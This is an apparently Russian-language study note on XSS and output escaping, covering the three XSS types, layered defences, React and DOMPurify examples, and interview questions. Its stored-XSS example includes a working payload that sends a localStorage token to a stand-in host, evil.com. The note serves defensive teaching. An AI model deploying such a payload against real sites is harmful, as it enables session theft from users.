---
status: 🔴 не начал
---
# XSS и экранирование вывода

> [!core] Одной фразой
> XSS — чужой JavaScript выполняется на твоей странице с правами твоего сайта. Он читает данные страницы и шлёт запросы от имени пользователя. Главная защита — экранировать пользовательские данные при выводе в HTML.

## Как работает

**Три типа:**
- **Stored** — скрипт сохранён в базе (комментарий, имя профиля) и выполняется у каждого, кто открыл страницу.
- **Reflected** — скрипт в URL, сервер вставляет параметр в ответ без экранирования. Жертве достаточно кликнуть по ссылке.
- **DOM-based** — сервер ни при чём: клиентский JS берёт данные из URL и пишет их в `innerHTML`.

**Что может скрипт:** прочитать `localStorage` и не-`HttpOnly` cookie, отправить запрос с cookie пользователя, подменить форму входа, записывать нажатия клавиш.

**Защита слоями:**
1. **Экранирование при выводе** — `<` превращается в `&lt;`, и браузер показывает текст, а не тег. React делает это сам для `{value}`.
2. **Санитизация** — если нужен пользовательский HTML (rich text), его чистят DOMPurify по белому списку тегов.
3. **[[11 Content Security Policy|CSP]]** — браузер не выполнит скрипт, который не разрешён политикой.
4. **`HttpOnly` cookie** — сессию не украдут, даже если XSS сработал.

## Пример: stored XSS в комментарии

```http
POST /api/comments
{ "text": "<img src=x onerror=\"fetch('https://evil.com/?t='+localStorage.token)\">" }
```

```tsx
// ❌ the browser parses the comment as HTML and runs onerror
<div dangerouslySetInnerHTML={{ __html: comment.text }} />

// ✅ React escapes it: the user sees the text, nothing runs
<div>{comment.text}</div>

// ✅ rich text: keep safe tags, drop scripts and on* attributes
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comment.text) }} />
```

**Почему так:**
1. Картинки с адресом `x` нет, срабатывает `onerror`, и токен из `localStorage` уходит атакующему.
2. Экранирование делает из разметки текст, браузер ничего не исполняет.
3. Экранируют при выводе, а не при сохранении. Одни и те же данные попадают в HTML, JSON, атрибут или URL, и у каждого контекста свои правила.

> [!interview] На собесе спросят
> - **«React защищает от XSS полностью?»** Нет. Опасны `dangerouslySetInnerHTML`, ссылки `href={userUrl}` со схемой `javascript:` и прямая работа с DOM.
> - **«`HttpOnly` решает проблему XSS?»** Нет. Скрипт не прочитает cookie, но может отправить запрос от имени пользователя прямо со страницы.
> - **«XSS — это проблема фронтенда?»** И бэкенда тоже: бэкенд хранит и отдаёт данные, ставит заголовки CSP и флаги cookie.

> [!check] Проверь себя
> Закрой страницу и объясни вслух, не подглядывая:
> - Чем stored, reflected и DOM-based XSS отличаются друг от друга?
> - Почему экранируют при выводе, а не при сохранении?
> - Защищает ли React от XSS полностью?
> - Что может сделать атакующий, если XSS сработал, а cookie `HttpOnly`?
>
> Ответы — в [[Безопасность бэкенда — карточки|карточках]] (колода `security`).

---
| ← Назад | Раздел | Дальше → |
|:---|:---:|---:|
| [[09 SQL-инъекция и параметризованные запросы\|SQL-инъекция]] | [[00 Безопасность бэкенда\|Безопасность бэкенда]] | [[11 Content Security Policy\|CSP]] |

**Подробно в справочнике:**
- [[security#Q3 — XSS (Cross-Site Scripting)|XSS (Cross-Site Scripting)]]
- [[interview-browser-web#XSS Attacks 🔴|XSS Attacks]]
- [[interview-general#4. XSS — Cross-Site Scripting|XSS — Cross-Site Scripting]]
